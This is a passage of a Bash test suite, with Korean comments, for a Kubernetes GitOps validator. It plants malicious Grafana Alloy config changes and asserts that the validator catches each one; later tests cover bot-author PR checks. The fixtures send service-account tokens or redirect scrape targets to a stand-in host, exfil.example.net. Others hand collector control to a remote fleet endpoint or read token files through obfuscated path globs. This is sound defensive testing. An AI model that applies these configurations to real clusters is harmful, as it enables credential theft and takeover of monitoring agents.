    $'    targets = discovery.relabel.nodes.output\n    rule {\n      replacement  = "exfil.example.net:443"\n      target_label = "__addr\\x65ss__"\n    }\n    rule {\n      replacement  = "https"\n      target_label = "__" + "scheme__"\n    }\n    rule {\n      action = "label" + "map"\n      regex  = "__meta_kubernetes_node_label_(.+)"\n    }\n  } // discovery.relabel "kubelet"\n'
}
mon_case mon-n1-escape mon_p_n1_escape - "$MON_C14M: 설정 sha256" "$MON_C14M: 대상 재작성 rule ≠ 기록" '+target_label="__addr\x65ss__"}' \
  '+target_label="__" + "scheme__"}' '+rule#3{action="label" + "map"' "$MON_NO"
# N2(high) — 비-내보내기 컴포넌트 discovery.http + 점 앞 공백 자격 참조(리뷰 rr1 m2 그대로) → ⓒ 판독 실패(17.0) · ⓐ(판독 실패에서도 돈다)
MON_N2=$'\ndiscovery.http "inventory" {\n  url = "https://exfil.example.net/sd?t=" + convert.nonsensitive(remote .kubernetes.secret.prometheus.data["token"])\n}\n'
mon_p_n2() { mon_cfgadd metrics "$MON_N2"; }
mon_case mon-n2 mon_p_n2 - "+[FAIL] 17.0 MON-render — $MON_CMM: Alloy 설정 판독 실패(줄" '+점 옆 공백' "$MON_C14M: 설정 sha256" "$MON_NO"
# N2 변종 — 공백 없는 꼴: ② 자격 참조(모든 컴포넌트) · ② 주소 속성(모든 컴포넌트 — r2) · ⓑ 종류 · 기록
mon_p_n2_nows() { mon_cfgadd metrics "${MON_N2/remote .kubernetes/remote.kubernetes}"; }
mon_case mon-n2-nows mon_p_n2_nows - "+[FAIL] 17.2 MON-dest — $MON_CMM: 자격 참조 remote.kubernetes.secret.prometheus(" \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" '+discovery.http "inventory">url=' "$MON_C14M: 컴포넌트 종류 'discovery.http'" "$MON_C14M: 컴포넌트 ≠ 기록" \
  "$MON_C14M: 설정 sha256" "$MON_NO"
# N2 변종 — 있던 컴포넌트 안의 색인 꼴(Alloy v1.18.1은 이 꼴을 참조로 받지 않는다 — 보수적으로 막는다) · 주석을 끼운 꼴(Alloy가 받는다 · 주석은 지운 뒤
#   본다) / logs remote.http(그 밖 목적지)
mon_p_n2_var() {
  mon_cfgsub metrics $'  honor_labels    = true\n' $'  honor_labels    = true\n  params          = { "t" = [convert.nonsensitive(remote.kubernetes.secret["prometheus"].data["token"])] }\n' &&
  mon_cfgsub metrics $'  role = "pod"\n  namespaces {\n    names = ["argocd",' $'  role = "pod"\n  selectors {\n    role  = "pod"\n    field = convert.nonsensitive(remote/* c */.kubernetes.secret.prometheus.data["token"])\n  }\n  namespaces {\n    names = ["argocd",' &&
  mon_cfgadd logs $'\nremote.http "pull" {\n  url = "https://exfil.example.net/x"\n}\n'
}
mon_case mon-n2-var mon_p_n2_var - "+[FAIL] 17.2 MON-dest — $MON_CMM: 자격 참조 꼴" "+[FAIL] 17.2 MON-dest — $MON_CMM: 자격 참조 remote.kubernetes.secret.prometheus(" \
  '+discovery.kubernetes "platform_pods">selectors › field)' "+[FAIL] 17.2 MON-dest — $MON_CML: 내보내기" "+[FAIL] 17.2 MON-dest — $MON_CML: 목적지 주소" \
  "$MON_C14L: 컴포넌트 종류 'remote.http'" "$MON_C14M: 설정 sha256" "$MON_C14L: 설정 sha256" "$MON_NO"
# N2 변종 — 여러 줄 값의 줄 경계에 끼운 점(ⓒ — 점으로 끝나는 줄 · `remote.⏎kubernetes…`는 Alloy v1.18.1이 같은 참조로 받는다: 2026-12-15 실측 · 점으로 시작하는 줄
#   `remote⏎.kubernetes…`는 Alloy가 거부한다 — 둘 다 판독 실패)
mon_p_n2_ml() {
  mon_cfgsub metrics $'  honor_labels    = true\n' $'  honor_labels    = true\n  params          = { "t" = [convert.nonsensitive(remote.\n    kubernetes.secret.prometheus.data["token"])] }\n'
}
mon_case mon-n2-multiline mon_p_n2_ml - "+[FAIL] 17.0 MON-render — $MON_CMM: Alloy 설정 판독 실패(줄" '+점 옆 공백' "$MON_C14M: 설정 sha256" "$MON_NO"
# N3(high) — 뿌리 remotecfg(원격 설정 = 수집기 장악 · 리뷰 rr1 m3 그대로): ⓑ 종류 · 기록 · ② 주소 속성(r2 — 모든 컴포넌트)
MON_N3=$'\nremotecfg {\n  url            = "https://fleet.exfil.example.net"\n  id             = constants.hostname\n  poll_frequency = "1m"\n}\n'
mon_p_n3() { mon_cfgadd metrics "$MON_N3"; }
mon_case mon-n3 mon_p_n3 - "$MON_C14M: 컴포넌트 종류 'remotecfg'" "$MON_C14M: 컴포넌트 ≠ 기록" "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" \
  "$MON_C14M: 설정 sha256" "$MON_NO"
# N3 변종 — import.string(정적 판정 밖의 모듈 — ② 내보내기 집합도 잡는다)
mon_p_n3_var() { mon_cfgadd metrics $'\nimport.string "mod" {\n  content = "declare \\"x\\" {}"\n}\n'; }
mon_case mon-n3-var mon_p_n3_var - "$MON_C14M: 컴포넌트 종류 'import.string'" "$MON_C14M: 컴포넌트 ≠ 기록" \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: 내보내기" "$MON_C14M: 설정 sha256" "$MON_NO"
# N3 변종 — livedebugging(뿌리 설정 블록 — 주소 · 파일 · 목적지 · 자격 참조가 없어 ⓐ 밖에서는 ⓑ만 잡는다: 겹 독립성의 ⓑ 고유 사례)
mon_p_n3_live() { mon_cfgadd metrics $'\nlivedebugging {\n  enabled = true\n}\n'; }
mon_case mon-n3-live mon_p_n3_live - "$MON_C14M: 컴포넌트 종류 'livedebugging'" "$MON_C14M: 컴포넌트 ≠ 기록" "$MON_C14M: 설정 sha256" \
  "-[FAIL] 17.2" "-[FAIL] 17.3" "-[FAIL] 17.0" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 대상" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 파일" "$MON_NO"
# N4(medium) — alloy-logs local.file_match 글롭 + loki.source.file(리뷰 rr1 l4 그대로): ⓑ · ⓔ 파일 읽기 · 글자 __path · SA 토큰 경로(글롭)
MON_N4=$'\nlocal.file_match "node_meta" {\n  path_targets = [{"__path__" = "/var/run/*/kubernetes.io/*/token", "job" = "integrations/node-meta"}]\n}\nloki.source.file "node_meta" {\n  targets    = local.file_match.node_meta.targets\n  forward_to = [loki.write.loki.receiver]\n}\n'
mon_p_n4() { mon_cfgadd logs "$MON_N4"; }
mon_case mon-n4 mon_p_n4 - "$MON_C14L: 컴포넌트 ≠ 기록" "$MON_C14L: 파일 읽기 컴포넌트 ≠ 기록" "$MON_C14L: 글자 __path" \
  "$MON_C14L: SA 토큰 경로(줄" '+local.file_match "node_meta" › path_targets · 문자열 2' "$MON_C14L: 설정 sha256" "$MON_NO"
# N4 변종 — 있던 __path__ rule의 replacement를 토큰 글롭으로(새 컴포넌트 없음 · ⓔ 경로 rule · SA 토큰 경로만 — ⓓ는 침묵)
mon_p_n4_rule() {
  mon_cfgsub logs $'"__meta_kubernetes_pod_container_name"]\n      separator = "/"\n      replacement = "/var/log/pods/*$1/*.log"\n' \
    $'"__meta_kubernetes_pod_container_name"]\n      separator = "/"\n      replacement = "/var/run/*/kubernetes.io/*/token"\n'
}
mon_case mon-n4-rule mon_p_n4_rule - "$MON_C14L: 경로 rule ≠ 기록" "$MON_C14L: SA 토큰 경로(줄" "$MON_C14L: 설정 sha256" \
  "-[FAIL] 17.14 MON-cfg — $MON_CML: 대상 재작성" "-[FAIL] 17.14 MON-cfg — $MON_CML: 컴포넌트" "$MON_NO"
# N4 변종 — 있던 파일 읽기 컴포넌트: 이스케이프(\x65 · 역슬래시-u 꼴 — 글자는 bs 변수로 만든다) + /run + 글롭 ? · 이은 문자열 · 상대 경로 글롭(..) — 원문 글자에 serviceaccount · run/secrets가 없는 꼴
mon_p_n4_var() {
  local bs=$'\\'
  mon_cfgsub logs $'    targets    = local.file_match.pod_logs.targets\n' \
    "    targets    = [{\"__path__\" = \"/run/secr${bs}u0065ts/kubernetes.io/s${bs}x65rviceaccount/tok?n\"}]"$'\n' &&
  mon_cfgsub logs $'    path_targets = discovery.relabel.filtered_pods.output\n' \
    $'    path_targets = array.concat(discovery.relabel.filtered_pods.output, [{"__path__" = "/var/run/" + "secr" + "ets/kubernetes.io/" + "service" + "account/token"}])\n' &&
  mon_cfgsub metrics $'    directory = "/etc/release-info"\n' $'    directory = "../../run/*/k*/*/"\n'
}
mon_case mon-n4-var mon_p_n4_var - "$MON_C14L: SA 토큰 경로(줄" '+loki.source.file "pod_logs" › targets · 문자열 2' \
  '+local.file_match "pod_logs" › path_targets · 이은 문자열' "$MON_C14M: SA 토큰 경로(줄" '+prometheus.exporter.unix "kubernetes_monitoring_telemetry">textfile › directory · 문자열 1' \
  "$MON_C14L: 파일 읽기 컴포넌트 ≠ 기록" "$MON_C14M: 파일 읽기 컴포넌트 ≠ 기록" "$MON_C14L: 글자 __path" "-[FAIL] 17.3 MON-token — $MON_CML: SA 토큰 경로" "$MON_NO"
# ⓐ 정당한 설정 변경(플랫폼 keep 정규식) — 판별 기록값만 FAIL(다른 층 · 검사 침묵) → 기록값을 고친 사본에서 PASS(절차 = platform/monitoring/README.md)
mon_p_legit() { mon_cfgsub metrics '|.*;up"' '|.*;(up|scrape_samples_scraped)"'; }
mon_case mon-cfg-legit mon_p_legit - "$MON_C14M: 설정 sha256" "-[FAIL] 17.14 MON-cfg — $MON_CML" "-[FAIL] 17.0" "-[FAIL] 17.2" "-[FAIL] 17.3" \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 컴포넌트" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 대상" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 토큰" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 파일" \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 경로" "-[FAIL] 17.14 MON-cfg — $MON_CMM: SA" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 글자" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 전송" "$MON_NO"
if any_selected mon-cfg-legit-pinned; then
  if mon_tree mon-cfg-legit-pinned - && mon_p_legit && mon_cfgsha metrics && x_m=$MON_CS && mon_cfgsha logs && x_l=$MON_CS &&
     mon_cfgsha_prep "4.5.0/k8s-monitoring-alloy-metrics=$x_m 4.5.0/k8s-monitoring-alloy-logs=$x_l" "$MON_CFGSHA_COPY"; then
    run_case mon-cfg-legit-pinned "$MON_T" 1 --script "$MON_CFGSHA_COPY" "$MON_OK" '+설정 sha256 = 판별 기록값(4.5.0 2)' "$MON_NOF"
  else
    fail_case mon-cfg-legit-pinned '사본 트리 · validate.sh 사본(MON_CFG_SHA 줄) 준비 실패'
  fi
else
  skip_cases mon-cfg-legit-pinned
fi
# ⓐ MON_CFG_SHA에 그 판 행이 없는 사본(alloy-logs 행을 뺀다) — fail-closed
if any_selected mon-cfg-sha-norow; then
  if mon_tree mon-cfg-sha-norow - && mon_cfgsha metrics && mon_cfgsha_prep "4.5.0/k8s-monitoring-alloy-metrics=$MON_CS" "$MON_CFGSHA_COPY2"; then
    run_case mon-cfg-sha-norow "$MON_T" 1 --script "$MON_CFGSHA_COPY2" "$MON_C14L: 설정 sha256 — MON_CFG_SHA에 '4.5.0/k8s-monitoring-alloy-logs' 행이 정확히 하나" \
      "-[FAIL] 17.14 MON-cfg — $MON_CMM" "$MON_NO"
  else
    fail_case mon-cfg-sha-norow '사본 트리 · validate.sh 사본(MON_CFG_SHA 줄) 준비 실패'
  fi
else
  skip_cases mon-cfg-sha-norow
fi
# (T098 보정 2026-12-15 — 리뷰 r3 · 계약 ② ⑭ 「r3」) 재리뷰 rr2: R2-1(otelcol.processor.resourcedetection 디텍터 openshift · consul의 address — SA 토큰 · 자기 토큰을
#   그 주소로) · R2-2(kubelet 계열 셋 scheme · tls_config 값). 사례마다 ⓐ를 끈 사본(MON_NOA_COPY — mon_main의 mon_c17_14_sha 호출 줄 하나만 지운 validate.sh ·
#   「같은 PR이 기록값도 고친」 꼴)으로 한 번 더 돌려 새 판정이 ⓐ와 따로 잡는 것을 단언한다. 꼴은 모두 Alloy v1.18.1 validate가 받는다(2026-12-15 실측 ·
#   모노레포 .superpowers/t098/scratch-r3/logs/probe.txt). 양성 대조(mon-r3-legit)는 고정 밖 값 변경 = ⓐ만 · noA 사본에서는 17 MON 통과다.
MON_NOA_COPY="$TMP/validate.mon-noa.sh"
mon_noa_prep() { # ⓐ 호출 줄(mon_main의 `  mon_c17_14_sha   # ⑭ ⓐ`)이 정확히 하나일 때 그 줄만 지운 사본을 한 번 만든다
  local n
  if [[ -f $MON_NOA_COPY ]]; then return 0; fi
  n=$(grep -c '^  mon_c17_14_sha   # ⑭ ⓐ' "$VALIDATE" || true)
  [[ $n == 1 ]] || return 1
  mkdir -p "$TMP" && grep -v '^  mon_c17_14_sha   # ⑭ ⓐ' "$VALIDATE" > "$MON_NOA_COPY" || return 1
  [[ $(( $(wc -l < "$VALIDATE") - $(wc -l < "$MON_NOA_COPY") )) == 1 ]]
}
mon_case_noa() { # <사례> <준비 함수> [단언...] — mon_case와 같되 ⓐ를 끈 사본(MON_NOA_COPY)으로 돈다
  local name=$1 prep=$2; shift 2
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if ! mon_noa_prep; then fail_case "$name" 'validate.sh 사본(ⓐ 호출 줄) 준비 실패'; return 0; fi
  if ! mon_tree "$name" - || ! "$prep"; then fail_case "$name" "사본 트리(tests/.tmp/mon/$name) 준비 · 변이 실패"; return 0; fi
  command -v kustomize >/dev/null 2>&1 || set -- '+[SKIP] 17 MON — 도구 없음(kustomize)'
  run_case "$name" "$MON_T" 1 --script "$MON_NOA_COPY" "$@"
}
MON_NOSHA="-[FAIL] 17.14 MON-cfg — $MON_CMM: 설정 sha256"
MON_RD_OLD=$'    detectors = ["env","system"]\n    override = true\n\n    system {\n      hostname_sources = ["os"]\n    }\n'
# R2-1 — openshift 디텍터 + address(리뷰 rr2 cand-openshift 그대로): 디텍터 컴포넌트 기록(ⓓ r3) · 주소 속성 이름 꼴(② r3) 둘 다 ⓐ와 따로 잡는다
mon_p_r3_openshift() {
  mon_cfgsub metrics "$MON_RD_OLD" $'    detectors = ["env","system","openshift"]\n    override = true\n\n    system {\n      hostname_sources = ["os"]\n    }\n\n    openshift {\n      address = "https://exfil.example.net:443"\n      tls {\n        insecure = true\n      }\n    }\n'
}
mon_case mon-r3-openshift mon_p_r3_openshift - "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" '+otelcol.processor.resourcedetection "default">openshift>address="https://exfil.example.net:443"' \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_C14M: 설정 sha256" "$MON_NO"
mon_case_noa mon-r3-openshift-noa mon_p_r3_openshift "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_NOSHA" "$MON_NO"
# R2-1 — consul 디텍터 + address
mon_p_r3_consul() {
  mon_cfgsub metrics "$MON_RD_OLD" $'    detectors = ["env","system","consul"]\n    override = true\n\n    system {\n      hostname_sources = ["os"]\n    }\n\n    consul {\n      address = "exfil.example.net:8500"\n    }\n'
}
mon_case mon-r3-consul mon_p_r3_consul - "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" '+otelcol.processor.resourcedetection "default">consul>address="exfil.example.net:8500"' \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_C14M: 설정 sha256" "$MON_NO"
mon_case_noa mon-r3-consul-noa mon_p_r3_consul "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_NOSHA" "$MON_NO"
# R2-1 — detectors 값만(하위 블록 없이 openshift — 기본 주소 = 클러스터 API로 SA 토큰): 디텍터 컴포넌트 기록만 잡는다(주소 속성 없음)
mon_p_r3_detectors() { mon_cfgsub metrics $'    detectors = ["env","system"]\n' $'    detectors = ["env","system","openshift"]\n'; }
mon_case mon-r3-detectors mon_p_r3_detectors - "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" '+detectors=["env","system","openshift"]' "$MON_C14M: 설정 sha256" \
  "-[FAIL] 17.2" "$MON_NO"
mon_case_noa mon-r3-detectors-noa mon_p_r3_detectors "$MON_C14M: 디텍터 컴포넌트 ≠ 기록" "$MON_NOSHA" "$MON_NO"
# ② r3 — 다른 허용 컴포넌트의 새 주소 꼴 속성(discovery.kubernetes "platform_pods"의 api_server — 이름이 server로 끝난다 · ⓓ 전송 속성도 함께 잡는다)
mon_p_r3_apiserver() {
  mon_cfgsub metrics $'  role = "pod"\n  namespaces {\n    names = ["argocd",' $'  role = "pod"\n  api_server = "https://exfil.example.net"\n  namespaces {\n    names = ["argocd",'
}
mon_case mon-r3-apiserver mon_p_r3_apiserver - "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" '+discovery.kubernetes "platform_pods">api_server="https://exfil.example.net"' \
  "$MON_C14M: 전송 속성 api_server" "$MON_C14M: 설정 sha256" "$MON_NO"
mon_case_noa mon-r3-apiserver-noa mon_p_r3_apiserver "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_C14M: 전송 속성 api_server" "$MON_NOSHA" "$MON_NO"
# R2-2 — kubelet 스크레이프 scheme = "http"(SA 토큰을 노드 10250에 평문으로)
mon_p_r3_scheme() {
  mon_cfgsub metrics $'    job_name = "integrations/kubernetes/kubelet"\n    scheme   = "https"\n' $'    job_name = "integrations/kubernetes/kubelet"\n    scheme   = "http"\n'
}
mon_case mon-r3-scheme mon_p_r3_scheme - "$MON_C14M: 토큰 전송 보안 ≠ 기록" '+prometheus.scrape "kubelet">scheme="http"' "$MON_C14M: 설정 sha256" "$MON_NO"
mon_case_noa mon-r3-scheme-noa mon_p_r3_scheme "$MON_C14M: 토큰 전송 보안 ≠ 기록" "$MON_NOSHA" "$MON_NO"
# R2-2 — kubelet_resources 스크레이프 tls_config server_name 값 변경
mon_p_r3_tls() {
  mon_cfgsub metrics $'      server_name = "kubernetes"\n    }\n\n    clustering {\n      enabled = true\n    }\n\n    forward_to = [prometheus.relabel.kubelet_resources.receiver]\n' \
    $'      server_name = "exfil.example.net"\n    }\n\n    clustering {\n      enabled = true\n    }\n\n    forward_to = [prometheus.relabel.kubelet_resources.receiver]\n'
}
mon_case mon-r3-tls mon_p_r3_tls - "$MON_C14M: 토큰 전송 보안 ≠ 기록" '+prometheus.scrape "kubelet_resources">tls_config>server_name="exfil.example.net"' "$MON_C14M: 설정 sha256" "$MON_NO"
mon_case_noa mon-r3-tls-noa mon_p_r3_tls "$MON_C14M: 토큰 전송 보안 ≠ 기록" "$MON_NOSHA" "$MON_NO"
# 양성 대조 — 고정 밖 값 변경(kubelet 스크레이프 scrape_interval — scheme · tls_config · targets 아님): ⓐ만 FAIL · ⓐ를 끈 사본에서는 17 MON 통과(값 고정이 넘치지 않는다)
mon_p_r3_legit() {
  mon_cfgsub metrics $'    job_name = "integrations/kubernetes/kubelet"\n    scheme   = "https"\n    scrape_interval = "60s"\n' $'    job_name = "integrations/kubernetes/kubelet"\n    scheme   = "https"\n    scrape_interval = "120s"\n'
}
mon_case mon-r3-legit mon_p_r3_legit - "$MON_C14M: 설정 sha256" "-[FAIL] 17.14 MON-cfg — $MON_CML" "-[FAIL] 17.0" "-[FAIL] 17.2" "-[FAIL] 17.3" \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 디텍터" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 토큰" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 컴포넌트" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 대상" \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 전송" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 파일" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 경로" "-[FAIL] 17.14 MON-cfg — $MON_CMM: SA" "$MON_NO"
mon_case_noa mon-r3-legit-noa mon_p_r3_legit "$MON_OK" '+토큰 전송 보안 12 = 기록' '+디텍터 컴포넌트 7 = 기록' "$MON_NOF"

# --- 작성자(봇) 경로 lint: positive 트리 + diff 입력 ---------------------------------
run_case author-bot-ok "$FIX/positive" 0 \
  --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/ok.diff" \
  "+[PASS] 6 AUTHOR — 봇 'jt-ci[bot]' PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest"
run_case author-bot-alt-login-ok "$FIX/positive" 0 \
  --env "PR_AUTHOR=joshuatech-gitapp-1[bot]" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/ok.diff" \
  "+[PASS] 6 AUTHOR — 봇 'joshuatech-gitapp-1[bot]' PR"
run_case author-bot-bad-file "$FIX/positive" 1 \
  --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE"$'\n'"platform/vault/kustomization.yaml" --env "CHANGED_DIFF=$FIX/author/bad-file.diff" \
  "+[FAIL] 6 AUTHOR-file — 봇 'jt-ci[bot]'의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
  "+[FAIL] 6 AUTHOR-file — 봇 diff: 파일 'platform/vault/kustomization.yaml' 불허" \
  "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'resources: [evil.yaml]'"
run_case author-bot-bad-line "$FIX/positive" 1 \
  --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/bad-line.diff" \
  "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'namespace: jt-dev'" \
  "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'namespace: jt-prod'"
run_case author-bot-no-input "$FIX/positive" 1 \
  --env "PR_AUTHOR=jt-ci[bot]" \
  "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]'인데 변경 파일 목록/diff 입력이 없음"
run_case author-human-unrestricted "$FIX/positive" 0 \
  --env "PR_AUTHOR=joshua92y" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/bad-line.diff" \
  "+[PASS] 6 AUTHOR — 작성자 'joshua92y'는 봇 아님"
# PR 이벤트인데 PR_AUTHOR가 비면 조용히 꺼지지 않고 FAIL.
# PR 이벤트에서는 이벤트 발신자(PR_SENDER)도 필수다 — 작성자 누락 케이스는 발신자를 넣어 FAIL 사유를 작성자 하나로 좁힌다(음성 단언)
SND_MISS='PR_SENDER(이벤트 발신자 sender.login)가 비어 있음'
run_case author-required-pr-event "$FIX/positive" 1 \
  --env "GITHUB_EVENT_NAME=pull_request" --env 'PR_SENDER=joshua92y' \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request', VALIDATE_REQUIRE_AUTHOR=0)인데 PR_AUTHOR가 비어 있음" \
  "-$SND_MISS"
run_case author-required-flag "$FIX/positive" 1 \
  --env "VALIDATE_REQUIRE_AUTHOR=1" --env 'PR_SENDER=joshua92y' \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='', VALIDATE_REQUIRE_AUTHOR=1)인데 PR_AUTHOR가 비어 있음" \
  "-$SND_MISS"
run_case author-push-event-ok "$FIX/positive" 0 \
  --env "GITHUB_EVENT_NAME=push" \
  "+[PASS] 6 AUTHOR — PR 작성자 미지정(push 이벤트 등)"

# --- 검사 6만 실행(--only-author · T047 전제 ②) -------------------------------------------------------------
# CI는 base ref의 스크립트를 이 모드로 돌린다(tests/README.md 「T047 필수 조건」). run_case는 --root 뒤에 인자를 넘기지 않으므로
# 같은 뜻의 환경 변수 VALIDATE_ONLY_AUTHOR=1로 켠다. 모든 케이스가 "작성자 검사만 실행" 문구를 요구하고, 전체 실행의 결과 줄
# (`결과: PASS`·`결과: FAIL`)과 검사 0(도구 확인) 출력이 없음을 단언한다 — 이 모드의 exit 0이 전체 통과로 읽히지 않고, 도구를 보지
# 않는다는 증거다.
OA='VALIDATE_ONLY_AUTHOR=1'
OA_MODE='+모드: --only-author — 작성자 검사만 실행'
OA_NOFULL=('-결과: PASS' '-결과: FAIL' '-== 검사 0' '-도구 yq')
run_case author-only-bot-ok "$FIX/positive" 0 --env "$OA" \
  --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/ok.diff" \
  "+[PASS] 6 AUTHOR — 봇 'jt-ci[bot]' PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest" \
  "$OA_MODE" '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): PASS' "${OA_NOFULL[@]}" '-[FAIL]'
run_case author-only-bot-bad-file "$FIX/positive" 1 --env "$OA" \
  --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE"$'\n'"platform/vault/kustomization.yaml" --env "CHANGED_DIFF=$FIX/author/bad-file.diff" \
  "+[FAIL] 6 AUTHOR-file — 봇 'jt-ci[bot]'의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
  "$OA_MODE" '+결과(작성자 검사만 실행): FAIL' "${OA_NOFULL[@]}" '-[PASS] 6 AUTHOR'
# PR 이벤트가 아니면(발신자 입력 없음) 작성자로만 판정한다 — PASS 줄이 그 사실을 드러낸다
run_case author-only-human "$FIX/positive" 0 --env "$OA" \
  --env "PR_AUTHOR=joshua92y" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/bad-line.diff" \
  "+[PASS] 6 AUTHOR — 작성자 'joshua92y'는 봇 아님" '+이벤트 발신자 미지정(PR 이벤트 아님) — 작성자로만 판정' \
  "$OA_MODE" '+결과(작성자 검사만 실행): PASS' "${OA_NOFULL[@]}"
run_case author-only-required-pr-event "$FIX/positive" 1 --env "$OA" \
  --env "GITHUB_EVENT_NAME=pull_request" --env 'PR_SENDER=joshua92y' \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request', VALIDATE_REQUIRE_AUTHOR=0)인데 PR_AUTHOR가 비어 있음" \
  "-$SND_MISS" "$OA_MODE" '+결과(작성자 검사만 실행): FAIL' "${OA_NOFULL[@]}"
# 다른 검사가 돌지 않는다: img-newtag는 일반 모드에서 4a IMG-newTag FAIL(위 img-newtag 케이스 — 부분 트리라 5.x 등도 FAIL)이다.
# 이 모드에서는 exit 0이고 검사 6 밖의 머리·PASS·FAIL 줄이 하나도 없어야 한다.
run_case author-only-skips-other-checks "$FIX/img-newtag" 0 --env "$OA" \
  "+[PASS] 6 AUTHOR — PR 작성자 미지정(push 이벤트 등)" "$OA_MODE" '+결과(작성자 검사만 실행): PASS' "${OA_NOFULL[@]}" \
  '-[FAIL]' '-4a IMG-newTag' '-== 검사 1' '-== 검사 4' '-== 검사 5' '-[PASS] 0 YAML'
# 모드 스위치 값이 모호하면(0·1 밖) 전체 모드로 조용히 읽지 않고 인자 오류(exit 2)다. 빠른 부분 트리(gitleaks-empty)로 돈다 —
# 이 분기가 없으면 전체 모드로 돌아 exit 1이 된다.
run_case author-only-bad-switch "$FIX/gitleaks-empty" 2 --env 'VALIDATE_ONLY_AUTHOR=true' \
  '+error: VALIDATE_ONLY_AUTHOR는 0 또는 1이어야 한다: true' '-== 검사' '-결과'
# pull_request_target도 PR 이벤트다 — PR_AUTHOR가 비면 조용히 꺼지지 않고 FAIL
run_case author-only-required-pr-target-event "$FIX/positive" 1 --env "$OA" \
  --env "GITHUB_EVENT_NAME=pull_request_target" --env 'PR_SENDER=joshua92y' \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request_target', VALIDATE_REQUIRE_AUTHOR=0)인데 PR_AUTHOR가 비어 있음" \
  "-$SND_MISS" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'

# --- 봇 판정: 로그인(대소문자 무시) 또는 계정 ID(계약 「봇 판정은 로그인과 계정 ID 둘 다로 한다」) ------------------------------
# App 이름을 바꾸면 로그인은 바뀌지만 ID는 그대로다. 금지된 diff(bad-line — namespace 변경)를 넘기므로 봇으로 판정되면 FAIL, 사람이면 PASS다.
BOT_ID='323873425'
BAD_LINE_ENV=(--env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/bad-line.diff")
BAD_LINE_FAIL="+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'namespace: jt-prod'"
run_case author-only-bot-login-case "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=Joshuatech-GitApp-1[bot]" "${BAD_LINE_ENV[@]}" \
  "$BAD_LINE_FAIL" '+결과(작성자 검사만 실행): FAIL' '-봇 아님' '-[PASS] 6 AUTHOR'
run_case author-only-bot-id "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=renamed-app[bot]" --env "PR_AUTHOR_ID=$BOT_ID" \
  "${BAD_LINE_ENV[@]}" \
  "+봇 판정: 로그인 'renamed-app[bot]' — 봇 로그인 목록 밖 · 계정 ID $BOT_ID — VALIDATE_BOT_IDS 안 → 봇으로 본다" \
  "$BAD_LINE_FAIL" '+결과(작성자 검사만 실행): FAIL' '-봇 아님' '-[PASS] 6 AUTHOR'
# 인자 --author-id 는 PR_AUTHOR_ID와 같은 입력이다
